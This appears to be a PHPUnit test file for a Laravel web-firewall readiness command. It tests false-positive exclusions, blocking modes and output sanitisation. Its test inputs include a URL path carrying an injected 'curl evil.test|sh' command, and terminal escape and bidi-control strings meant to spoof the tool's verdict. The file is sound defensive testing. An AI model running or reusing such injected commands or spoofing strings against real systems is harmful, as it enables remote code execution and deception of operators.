        $output = $this->assertNotYet('XSS Script Tag on /{slug} (last: /about-us)', 'press FP next to each of its rows in the dashboard');
        $this->assertStringNotContainsString('threat-detection:exclude', $output);
    }

    #[Test]
    public function nor_is_the_home_page_whose_path_would_mean_every_page(): void
    {
        $this->anOrdinaryWeek();
        $this->visit('/?q=' . urlencode(self::EMBED), self::BROWSER, '203.0.113.77')->assertOk();

        $output = $this->assertNotYet('XSS Script Tag on /', 'press FP next to each of its rows in the dashboard');
        $this->assertStringNotContainsString('threat-detection:exclude', $output);
    }

    #[Test]
    public function what_the_requester_wrote_never_gets_into_a_command(): void
    {
        $this->anOrdinaryWeek();
        // Excluded as it was sent, this path would cover every post there is, and the quote would end the argument.
        $this->visit("/posts/*';curl%20evil.test|sh;'?q=" . urlencode(self::XSS), self::BROWSER, '203.0.113.77')->assertOk();

        $output = $this->assertNotYet("--path='posts/*'");

        preg_match_all('/^\s+php artisan .*$/m', $output, $commands);
        $this->assertNotEmpty($commands[0]);
        $this->assertStringNotContainsString('evil', implode("\n", $commands[0]));
    }

    #[Test]
    public function what_the_requester_wrote_cannot_write_on_the_terminal(): void
    {
        $this->anOrdinaryWeek();
        DB::table('threat_logs')->insert([
            'url' => "https://shop.test/posts/\x1b[2J\x1b]0;owned\x07<info>YES.</info>\u{202E}" . str_repeat('x', 500),
            'ip_address' => "203.0.113.77\n  YES. It looks safe to turn blocking on",
            'user_id' => "3\e[31m",
            'created_at' => now(),
        ] + array_diff_key((array) $this->rows()[1], ['id' => 1]));

        [$code, $output] = $this->ready();

        $this->assertSame(1, $code);
        $this->assertStringContainsString('1 request by 1 signed-in user', $output);
        $this->assertStringContainsString('<info>', $output, 'a tag was obeyed, not printed');
        $this->assertDoesNotMatchRegularExpression('/^\s*YES/m', $output);
        $this->assertDoesNotMatchRegularExpression('/[^\P{C}\n]/u', $output, 'a control character reached the terminal');
        $this->assertLessThan(200, max(array_map('mb_strlen', explode("\n", $output))));
    }

    #[Test]
    public function a_livewire_page_is_not_excluded_for_all_forms_at_once(): void
    {
        Route::middleware('web')->post('/livewire/update', fn () => 'ok');
        $this->anOrdinaryWeek();
        // What was typed before comes back in the snapshot, which Livewire signs.
        $update = fn (string $field, string $ip) => $this->call('POST', 'https://shop.test/livewire/update', [], $this->login(3), [], [
            'REMOTE_ADDR' => $ip,
            'CONTENT_TYPE' => 'application/json',
        ] + self::BROWSER, (string) json_encode(['components' => [[
            'snapshot' => json_encode(['data' => ['form' => [['body' => self::XSS]]], 'checksum' => 'f00']),
            'updates' => [$field => self::XSS],
            'calls' => [],
        ]]]))->assertOk();
        $update('form.body', '203.0.113.77');

        $output = $this->assertNotYet('XSS Script Tag on /livewire/update', 'safe_paths');
        $this->assertStringNotContainsString('threat-detection:exclude', $output);

        // As docs/tuning.md has it: that field is let through, and no other.
        config(['threat-detection.safe_paths' => ['components.*.updates.form.body', 'components.*.snapshot']]);
        $update('form.body', '203.0.113.78');
        $update('form.title', '203.0.113.79');

        $this->assertSame(0, DB::table('threat_logs')->where('ip_address', '203.0.113.78')->count());
        $this->assertSame('would_block', DB::table('threat_logs')->where('ip_address', '203.0.113.79')->value('action_taken'));
    }

    #[Test]
    public function a_site_in_a_folder_finds_its_pages_and_its_exclusions_work(): void
    {
        config(['app.url' => 'https://shop.test/store']);
        $this->anOrdinaryWeek();
        $server = ['SCRIPT_FILENAME' => '/var/www/store/index.php', 'SCRIPT_NAME' => '/store/index.php', 'REMOTE_ADDR' => '203.0.113.77'] + self::BROWSER;
        $this->call('GET', 'https://shop.test/store/search?q=' . urlencode(self::XSS), [], [], [], $server)->assertOk();

        $output = $this->assertNotYet('XSS Script Tag on /search', "--path='store/search'");

        $this->doAsItSays($output);
        $this->assertYes();
    }

    // ── with blocking on ───────────────────────────────────────────────────

    #[Test]
    public function with_blocking_on_it_says_whether_that_is_going_well(): void
    {
        $this->anOrdinaryWeek();
        config(['threat-detection.firewall.mode' => 'enforce']);
        $this->visit('/search?q=' . urlencode(self::UNION), ip: '198.51.100.200')->assertForbidden();

        [$code, $output] = $this->ready();

        $this->assertStringContainsString('Blocking now     on', $output);
        $this->assertStringContainsString('Blocking refused 1 request, and would have refused 16 more where or while it was off, from 9 addresses.', $output);
        $this->assertStringContainsString('ALL GOOD', $output);
        $this->assertStringContainsString('cannot say who was signed in', $output);
        $this->assertStringNotContainsString('Signed-in users', $output);
        $this->assertStringNotContainsString('THREAT_DETECTION_FIREWALL=enforce', $output);
        $this->assertSame(0, $code);
    }

    #[Test]
    public function when_it_has_been_on_all_the_time_there_is_no_would_have(): void
    {
        config(['threat-detection.firewall.mode' => 'enforce']);
        $this->on('2026-06-01 09:00:00')->visit('/search?q=' . urlencode(self::UNION))->assertForbidden();
        $this->on('2026-06-02 09:00:00');

        $this->assertStringContainsString('Blocking refused 1 request from 1 address.', $this->ready()[1]);

        $this->on('2026-07-01 09:00:00');

        $this->assertStringContainsString('Blocking refused nobody.', $this->ready()[1]);
    }

    #[Test]
    public function somebody_refused_on_a_page_behind_a_login_is_pointed_out(): void
    {
        $this->anOrdinaryWeek();
        $cookies = $this->login(3);
        config(['threat-detection.firewall.mode' => 'enforce']);
        $this->visit('/admin/posts/5', self::BROWSER, data: ['body' => self::XSS], cookies: $cookies)->assertForbidden();

        [$code, $output] = $this->ready();

        $this->assertStringContainsString('1 request to a page that people have to log in for', $output);
        $this->assertStringContainsString('LOOK AT THIS. Blocking is on, and the one above may be a real visitor who is being refused.', $output);
        $this->assertStringContainsString('threat-detection:enforcement pause', $output);
        $this->assertSame(1, $code);
    }

    #[Test]
    public function while_blocking_is_paused_the_way_back_is_resume(): void
    {
        $this->anOrdinaryWeek();
        config(['threat-detection.firewall.mode' => 'enforce']);
        Artisan::call('threat-detection:enforcement', ['action' => 'pause']);

        $output = $this->assertYes();

        $this->assertStringContainsString('paused (attacks are recorded, nobody is refused)', $output);
        $this->assertStringContainsString('threat-detection:enforcement resume', $output);
        $this->assertStringNotContainsString('THREAT_DETECTION_FIREWALL=enforce', $output);
    }

    #[Test]
    public function it_says_where_blocking_is_on_already(): void
    {
        $this->anOrdinaryWeek();
        config(['threat-detection.firewall.enforce_paths' => ['api/*', 'admin/*']]);

        $this->assertStringContainsString('on for api/*, admin/*, off everywhere else', $this->assertYes());
    }

    // ── when there is nothing to base an answer on ─────────────────────────

    /** @return array<string, array{0: array<string, mixed>, 1: string}> */
    public static function nothingToGoOn(): array
    {
        return [
            'the firewall is off' => [['threat-detection.firewall.mode' => 'off'], 'THREAT_DETECTION_FIREWALL=monitor'],
            'detection is off' => [['threat-detection.enabled' => false], 'Detection is switched off here'],
            'not in this environment' => [['threat-detection.enabled_environments' => ['production']], 'Detection is switched off here'],
            'the log is shorter than the question' => [['threat-detection.retention.enabled' => true, 'threat-detection.retention.days' => 3], 'Use --days=3 or less'],
        ];
    }

    #[Test]
    #[DataProvider('nothingToGoOn')]
    public function it_says_why_it_cannot_tell(array $settings, string $why): void
    {
        $this->anOrdinaryWeek();
        config($settings);

        [$code, $output] = $this->ready();

        $this->assertStringContainsString($why, $output);
        $this->assertStringNotContainsString('YES', $output);
        $this->assertSame(1, $code);
    }

    #[Test]
    public function without_the_migrations_it_says_how_to_run_them(): void
    {
        Schema::drop('threat_stats_minute');
        [$code, $output] = $this->ready();
        $this->assertStringContainsString('php artisan migrate', $output);
        $this->assertSame(1, $code);

        Schema::drop('threat_logs');
        [$code, $output] = $this->ready();
        $this->assertStringContainsString('php artisan migrate', $output);
        $this->assertSame(1, $code);
    }

    #[Test]
    public function the_number_of_days_must_be_one(): void
    {
        foreach (['0', '-7', 'week', '1.5', ''] as $days) {
            [$code, $output] = $this->ready(['--days' => $days]);

            $this->assertStringContainsString('--days takes a whole number of days', $output, "--days={$days}");
            $this->assertSame(1, $code);
        }
    }

    #[Test]
    public function a_shorter_look_leaves_out_what_was_put_right_before_it(): void
    {
        $this->anOrdinaryWeek();
        // Put right by a setting the log knows nothing about, such as safe_fields.
        $this->on('2026-06-07 10:00:00')->visit('/admin/posts/5', self::BROWSER, data: ['body' => self::XSS], cookies: $this->login(3))->assertOk();
        $this->on('2026-06-09 09:00:00');

        $this->assertNotYet('signed-in user');

        [$code, $output] = $this->ready(['--days' => '1']);
        $this->assertStringContainsString('the last 1 day', $output);
        $this->assertStringContainsString(self::YES, $output);
        $this->assertSame(0, $code);
    }

    #[Test]
    public function times_are_the_applications_own(): void
    {
        config(['app.timezone' => 'Asia/Colombo']);
        $this->anOrdinaryWeek();

        $this->assertStringContainsString('2026-06-01 14:30 (8 days)', $this->assertYes());
    }
}
